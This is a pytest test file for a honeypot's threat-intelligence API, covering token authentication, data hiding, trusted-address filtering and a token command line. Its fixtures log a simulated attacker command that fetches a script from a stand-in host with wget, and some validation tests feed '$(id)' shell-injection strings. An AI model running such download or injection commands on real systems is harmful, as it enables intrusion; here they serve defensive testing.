import hashlib
import json
from datetime import datetime, timedelta, timezone

import pytest
from pymongo import MongoClient

import api
import api_tokens
import rule_engine
import threatIntel
import trusted_ips

ATTACKER, PEER, OURS = "198.51.100.20", "198.51.100.21", "203.0.113.10"
CAMPAIGN = 3


def iso(dt):
    return rule_engine._format_utc_iso(dt)


def utcnow():
    return datetime.now(timezone.utc)


def bearer(token):
    return {"Authorization": f"Bearer {token}"}


@pytest.fixture
def token(db):
    return api_tokens.create(db, "opencti", None, utcnow())


@pytest.fixture
def get(client, token):
    return lambda path: client.get(path, headers=bearer(token))


@pytest.fixture
def hive(db):
    recent = utcnow() - timedelta(minutes=5)
    for number, ip in enumerate((ATTACKER, PEER, OURS)):
        events = [("Login successful", {"user": "root"}), ("wget http://192.0.2.99/a.sh", {"kind": "command"}),
                  (f"ping {OURS}", {"kind": "command"})]
        db["logs"].insert_many([{
            "_id": f"{number}{index}", "ip": ip, "protocol": "ssh", "action": action, "sensor_id": "sensor-1",
            "timestamp": iso(recent + timedelta(seconds=index)), **fields,
        } for index, (action, fields) in enumerate(events)])
        db["ip_stats"].insert_one({"_id": ip, "first_seen": iso(recent), "last_seen": iso(recent),
                                   "sensors": ["sensor-1"], "protocols": ["ssh"]})
        db["threats"].insert_one({
            "type": "ip", "ip": ip, "protocol-score": 90 - number, "base-score": 80 - number, "verdict": "malicious",
            "rules": [{"id": "MLS001", "name": "Rule", "severity": "high", "score": 80, "count": 1}],
            "last_seen": iso(recent), "sensors": ["sensor-1"], "log_count": 3,
            "campaign": {"id": CAMPAIGN, "name": "Dropper", "boost": 10, "peer_max_score": 80},
        })
        db["alerts"].insert_one({"_id": f"alert-{number}", "ip": ip, "rule_id": "MLS001", "rule_name": "Rule",
                                 "severity": "high", "score": 80, "status": "acknowledged",
                                 "created_at": iso(recent)})
        db["ip_notes"].insert_one({"_id": ip, "text": "Private note", "updated_at": iso(recent)})
    db["campaigns"].insert_one({
        "_id": CAMPAIGN, "name": "Dropper", "members": [ATTACKER, PEER, OURS], "size": 3,
        "first_seen": iso(recent), "last_seen": iso(recent), "created_at": iso(recent), "updated_at": iso(recent),
        "commands": [{"command": "uname -a", "members": 3}, {"command": f"ping {OURS}", "members": 3}],
    })
    db["meta"].insert_one({"_id": "campaigns", "last_error": "Internal detail", "moved": [{"id": 2, "into": CAMPAIGN}]})


def test_threats(get, hive):
    body = get("/api/v1/threats?limit=2").get_json()
    assert body["total"] == 3
    threat = body["threats"][1]
    assert (threat["ip"], threat["score"], threat["base_score"], threat["verdict"]) == (PEER, 89, 79, "malicious")
    assert threat["campaign"] == {"id": CAMPAIGN, "name": "Dropper", "boost": 10}
    assert (threat["geo"], threat["reasons"], threat["alert_count"]) == (None, [], 0)
    empty = get("/api/v1/threats?verdict=benign").get_json()
    assert (empty["threats"], empty["total"]) == ([], 0)
    assert get("/api/v1/threats?range=24h&sensor_id=sensor-1").get_json()["total"] == 3


def test_attacker(get, hive):
    body = get(f"/api/v1/attackers/{ATTACKER}").get_json()
    assert (body["ip"], body["score"], body["total_events"]) == (ATTACKER, 90, 3)
    assert body["campaign"] == {"id": CAMPAIGN, "name": "Dropper", "size": 3, "boost": 10}
    assert body["alerts"][0]["rule_id"] == "MLS001"
    assert body["sessions"][0]["commands"] == 2
    assert {row["value"] for row in body["iocs"]["ips"]} == {"192.0.2.99", OURS}


def test_attacker_hides_logs_notes_and_alert_statuses(get, hive):
    response = get(f"/api/v1/attackers/{ATTACKER}")
    assert not {"events", "note", "trusted"} & set(response.get_json())
    for private in ("Private note", "ping ", "alert-0", "_ids", "acknowledged"):
        assert private not in response.get_data(as_text=True)


def test_campaigns(get, hive):
    body = get("/api/v1/campaigns").get_json()
    assert (body["total"], [c["id"] for c in body["campaigns"]]) == (1, [CAMPAIGN])
    detail = get(f"/api/v1/campaigns/{CAMPAIGN}")
    assert [m["ip"] for m in detail.get_json()["members"]] == [ATTACKER, PEER, OURS]
    assert "Internal detail" not in detail.get_data(as_text=True)
    moved = get("/api/v1/campaigns/2")
    assert (moved.status_code, moved.get_json()["merged_into"]) == (404, CAMPAIGN)


def test_trusted_addresses_never_appear(db, get, hive):
    trusted_ips.add(db, trusted_ips.parse_entry("203.0.113.0/24"))
    for path in ("threats", "campaigns", f"campaigns/{CAMPAIGN}", f"attackers/{ATTACKER}"):
        response = get(f"/api/v1/{path}")
        assert response.status_code == 200
        assert OURS not in response.get_data(as_text=True)
    assert get("/api/v1/threats").get_json()["total"] == 2
    assert get(f"/api/v1/attackers/{OURS}").status_code == 404
    commands = get(f"/api/v1/campaigns/{CAMPAIGN}").get_json()["commands"]
    assert [row["command"] for row in commands] == ["uname -a"]

    trusted_ips.enforce(db)
    trusted_ips.remove(db, trusted_ips.parse_entry("203.0.113.0/24"))
    assert get(f"/api/v1/attackers/{OURS}").status_code == 404


@pytest.mark.parametrize("text, expected", [
    (f"ping {OURS}", True), (f"wget http://{OURS}:8080/a", True), (f"{OURS}.", True), ("ping6 2001:db8::5", True),
    ("curl http://[2001:db8::5]:80/a", True), (f"1{OURS}", False), ("2026-06-01T12:00:00.000000Z", False),
    ("echo face:cafe", False), ("", False),
])
def test_text_naming_a_trusted_address(text, expected):
    trusted = trusted_ips.TrustedIps([{"_id": "203.0.113.0/24"}, {"_id": "2001:db8::/32"}])
    assert api._names_trusted(text, trusted) is expected


@pytest.mark.parametrize("method", ["post", "put", "patch", "delete", "options"])
@pytest.mark.parametrize("path", ["threats", f"attackers/{ATTACKER}", f"attackers/{ATTACKER}/note", "alerts/1/status"])
def test_writes_are_refused(client, token, method, path):
    headers = {**bearer(token), "X-Melissae-Request": "1"}
    response = getattr(client, method)(f"/api/v1/{path}", headers=headers, json={"text": "x", "status": "resolved"})
    assert response.status_code == 405


@pytest.mark.parametrize("path", ["logs", "logs/search", "logs/export", "alerts", "alerts/count", "alerts/attackers",
                                  "notes", "sensors", "rules", "skills", "insights", "inspektor/status",
                                  "inspektor/report", "geoip/192.0.2.1", "ingest", "enroll", "", "../alerts"])
def test_other_endpoints_do_not_exist(get, path):
    assert get(f"/api/v1/{path}").status_code == 404


def test_every_route_needs_a_token(client):
    routes = [rule for rule in api.app.url_map.iter_rules() if rule.rule.startswith("/api/v1")]
    assert len(routes) == 4
    for rule in routes:
        path = rule.rule.replace("<ip>", ATTACKER).replace("<int:cid>", "1")
        assert rule.methods == {"GET", "HEAD", "OPTIONS"}
        assert client.get(path).status_code == 401
    assert client.get("/api/v1/unknown").status_code == 401


@pytest.mark.parametrize("header", [
    None, "", "Bearer", "Bearer ", "Bearer x", "Basic dXNlcjpwYXNz", "Bearer mls_" + "A" * 43, "Bearer {token}x",
    "Bearer {digest}", "{token}", "Token {token}", "Bearer {token} {token}",
])
def test_invalid_tokens(client, token, header):
    headers = {}
    if header is not None:
        digest = hashlib.sha256(token.encode()).hexdigest()
        headers["Authorization"] = header.format(token=token, digest=digest)
    response = client.get("/api/v1/threats", headers=headers)
    assert response.status_code == 401
    assert response.headers["WWW-Authenticate"].startswith("Bearer")
    assert response.headers["Cache-Control"] == "no-store"


def test_token_in_the_address_is_ignored(client, token):
    assert client.get(f"/api/v1/threats?token={token}&access_token={token}").status_code == 401


def test_revoked_token(db, client, token):
    other = api_tokens.create(db, "splunk", None, utcnow())
    assert client.get("/api/v1/threats", headers=bearer(token)).status_code == 200
    assert api_tokens.revoke(db, "opencti") is True
    assert client.get("/api/v1/threats", headers=bearer(token)).status_code == 401
    assert client.get("/api/v1/threats", headers=bearer(other)).status_code == 200


def test_expired_token(db, client):
    now = utcnow()
    live = api_tokens.create(db, "live", iso(now + timedelta(minutes=1)), now)
    dead = api_tokens.create(db, "dead", iso(now - timedelta(seconds=1)), now)
    assert client.get("/api/v1/threats", headers=bearer(live)).status_code == 200
    assert client.get("/api/v1/threats", headers=bearer(dead)).status_code == 401
    assert db["api_tokens"].find_one({"name": "dead"})["last_used_at"] is None


def test_only_the_hash_is_stored(db, token):
    assert token not in json.dumps(list(db["api_tokens"].find()))
    assert db["api_tokens"].find_one()["_id"] == hashlib.sha256(token.encode()).hexdigest()


def test_last_used_date(db, token):
    now = utcnow()
    used = lambda: db["api_tokens"].find_one()["last_used_at"]
    api_tokens.authenticate(db, token, now)
    api_tokens.authenticate(db, token, now + timedelta(seconds=30))
    assert used() == iso(now)
    api_tokens.authenticate(db, token, now + timedelta(seconds=61))
    assert used() == iso(now + timedelta(seconds=61))


@pytest.mark.parametrize("path, message", [
    ("threats?verdict=malicous", "Invalid verdict"), ("threats?range=1y", "Invalid range"),
    ("threats?limit=abc", "Invalid limit"), ("threats?skip=1", "skip"), ("threats?verdit=malicious", "verdit"),
    ("campaigns?skip=1", "skip"), ("campaigns?limit=x", "Invalid limit"), ("attackers/nope", "Invalid IP"),
    (f"attackers/{ATTACKER}?events=1", "events"),
])
def test_mistakes_are_reported(get, path, message):
    response = get(f"/api/v1/{path}")
    assert response.status_code == 400
    assert message in response.get_json()["error"]


@pytest.mark.parametrize("path", ["threats", "campaigns", "campaigns/1", f"attackers/{ATTACKER}"])
def test_database_down(client, token, monkeypatch, path):
    monkeypatch.setattr(api, "_mongo_client", MongoClient("mongodb://127.0.0.1:1", serverSelectionTimeoutMS=50))
    response = client.get(f"/api/v1/{path}", headers=bearer(token))
    assert (response.status_code, response.get_json()) == (500, {"error": "Database error"})


def test_dashboard_api_ignores_tokens(client, token, hive):
    for headers in ({}, bearer(token), {"Authorization": "Basic dXNlcjpwYXNz"}):
        assert [t["ip"] for t in client.get("/api/threats", headers=headers).get_json()] == [ATTACKER, PEER, OURS]
        assert client.get(f"/api/attackers/{ATTACKER}", headers=headers).get_json()["note"]["text"] == "Private note"
        assert client.get(f"/api/campaigns/{CAMPAIGN}", headers=headers).get_json()["meta"]


def test_scored_threats_are_served(db, get, now):
    db["alerts"].insert_one({"_id": "a", "ip": ATTACKER, "rule_id": "MLS001", "rule_name": "Rule", "severity": "critical",
                             "score": 90, "status": "new", "tags": ["ssh"], "mitre": ["T1110"], "sensor_id": "sensor-1",
                             "created_at": iso(now), "expires_at": now + timedelta(days=1)})
    threatIntel.recompute_threats(db)
    threat = get("/api/v1/threats").get_json()["threats"][0]
    assert (threat["ip"], threat["verdict"], threat["campaign"]) == (ATTACKER, "malicious", None)
    assert threat["score"] >= 90


@pytest.mark.parametrize("value, expected", [
    ("", None), ("90d", "2030-04-01T00:00:00.000000Z"), ("2030-12-31", "2031-01-01T00:00:00.000000Z"),
    ("2030-01-01", "2030-01-02T00:00:00.000000Z"),
])
def test_expiry(value, expected):
    assert api_tokens.parse_expiry(value, datetime(2030, 1, 1, tzinfo=timezone.utc)) == expected


@pytest.mark.parametrize("value", ["0d", "-1d", "90", "3m", "999999d", "2029-12-31", "2030-02-30", "31/12/2030",
                                   "2099-01-01", "$(id)"])
def test_refused_expiry(value):
    with pytest.raises(ValueError):
        api_tokens.parse_expiry(value, datetime(2030, 1, 1, tzinfo=timezone.utc))


def cli(capsys, *args):
    code = api_tokens.main(list(args))
    return code, capsys.readouterr().out.strip()


def test_command_line(db, client, capsys):
    assert cli(capsys, "list") == (0, "")
    code, out = cli(capsys, "create", "opencti", "90d")
    token = out.split("|")[0]
    assert code == 0
    assert client.get("/api/v1/threats", headers=bearer(token)).status_code == 200
    assert "already exists" in cli(capsys, "create", "opencti")[1]
    assert cli(capsys, "create", "splunk")[1].endswith("|never")
    for name in ("", "a b", "a|b", "-x", "$(id)", "x" * 65, "é", "a\n"):
        assert cli(capsys, "create", name)[0] == 2
    assert cli(capsys, "create", "x", "yesterday")[0] == 2

    rows = [row.split("|") for row in cli(capsys, "list")[1].splitlines()]
    assert [(row[0], row[2] == "never", row[3] == "never", row[4]) for row in rows] == [
        ("opencti", False, False, ""), ("splunk", True, True, "")]
    assert token not in cli(capsys, "list")[1]
    db["api_tokens"].update_one({"name": "splunk"}, {"$set": {"expires_at": iso(utcnow())}})
    assert cli(capsys, "list")[1].endswith("|expired")

    assert cli(capsys, "check", "opencti") == (0, "")
    assert cli(capsys, "revoke", "opencti") == (0, "")
    for action in ("check", "revoke"):
        assert cli(capsys, action, "opencti") == (2, "No token is named 'opencti'")
    assert cli(capsys, "create", "opencti")[0] == 0


def test_command_line_without_database(capsys, monkeypatch):
    real = api_tokens.MongoClient
    monkeypatch.setattr(api_tokens, "MongoClient",
                        lambda uri, **k: real("mongodb://127.0.0.1:1", serverSelectionTimeoutMS=50))
    assert cli(capsys, "list") == (1, "Cannot reach MongoDB. Is the manager started?")
